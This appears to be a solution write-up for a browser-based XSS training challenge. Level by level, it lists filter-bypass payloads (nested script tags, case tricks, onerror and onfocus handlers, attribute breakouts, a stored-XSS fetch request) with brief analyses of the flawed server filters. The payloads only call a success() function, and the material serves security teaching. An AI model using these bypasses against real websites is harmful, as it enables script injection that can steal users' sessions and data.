
0. Welcome
N/A

1. A Truly Disruptive Startup (3 points)
<script>success()</script>

Analysis: Basic XSS where input is reflected directly into the HTML body without sanitization.

2. No Script Allowed (3 points)
</script><script>success()</script>

Analysis: Bypassing a filter by closing the existing script context and starting a new one.

3. One More Time, Like You Mean It (3 points)
<scripscriptt>success()</scripscriptt>

Analysis: Bypassing a non-recursive filter that deletes the word "script" only once.

4. An Open-and-Shut Case (3 points)
<scrscriptipt>success()</scrscriptipt>

Analysis: Exploiting incomplete string replacement by nesting the forbidden "script" tag inside itself.

5. Time to Mix Things Up (3 points)
<sCripT>success()</sCripT>

Analysis: Case-insensitivity bypass; the filter only looks for lowercase tags while the browser executes any case.

6. A Picture is Worth a Thousand Words (3 points)
<img src=x onerror=success()>

Analysis: Using the onerror event handler to execute JavaScript when an image fails to load.

7. Between a Rock And a Hard Place (3 points)
<input autofocus onfocus=success()>

Analysis: Triggering onfocus automatically using the autofocus attribute.

8. Angle of Death (6 points)
Attack input: <<img src=x onerror=success()>>

Analysis: Bypassing a bracket filter by doubling the < and > symbols.

Server Code: q = q.replace(/<|>/g, '') (Removes brackets once without recursion).

9. All in a Day's Work
N/A

10. In the Wrong Place at the Wrong Time (3 points)
" onmouseover="success()" style="position:fixed;top:0;left:0;width:100%;height:100%;

Analysis: Breaking out of an HTML attribute using double quotes to inject a malicious event handler.

11. You Can't Win 'em All (6 points)
Attack input: "" onmouseover="success()" style="position:fixed;top:0;left:0;width:100%;height:100%;

Analysis: Bypassing quote filtering by using redundant double quotes that are partially removed.

Server Code: q = q.replace(/"/, '') (Only removes the first instance of a double quote).

12. When All is Said and Done (6 points)
Attack input: ' onmouseover='success()' style='position:fixed;top:0;left:0;width:100%;height:100%;

Analysis: Exploiting the server's failure to sanitize single quotes while it only filters double quotes.

Server Code: q = q.replace(/"/g, '&quot;') (Escapes double quotes but ignores single quotes used in the template).

13. When You Want a Job Done Right
N/A

14. Here Today and Gone Tomorrow (3 points)
Attack URL: /search?q=test&lang=en%22%20autofocus%20onfocus%3Dsuccess()%20x%3D%22

Analysis: URL parameter XSS; breaking the attribute context to inject an autofocus event.

Server Code: The application reflects the lang parameter directly into an HTML attribute without escaping.

15. The Early Bird Catches the Worm (3 points)
Attack input: </script><script>success()</script/>

Analysis: Using a trailing slash in the closing tag to bypass weak sanitization logic.

Server Code: The server attempts to sanitize script tags but fails to handle non-standard closing syntax like </script/>.

16. Tying Up Loose Ends (3 points)
Attack input: <<//script><script>alert(success())<<//script>>

Analysis: Complex bypass for filters removing </ by doubling symbols to leave a valid tag after filtering.

Server Code: A filter designed to strip </ and script tags non-recursively.

17. Take a Page Out of Their Book (6 points)
Attack code (Console):

JavaScript

fetch('/comment', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    text: "<img src=x onerror='success()'>"
  }),
})
Analysis: Stored XSS; the payload is saved on the server and executed for every user who views the page.

Server Code: app.post('/comment', ...) - The server accepts JSON input and stores the text field directly in the database without output encoding.

18. Congrats
N/A
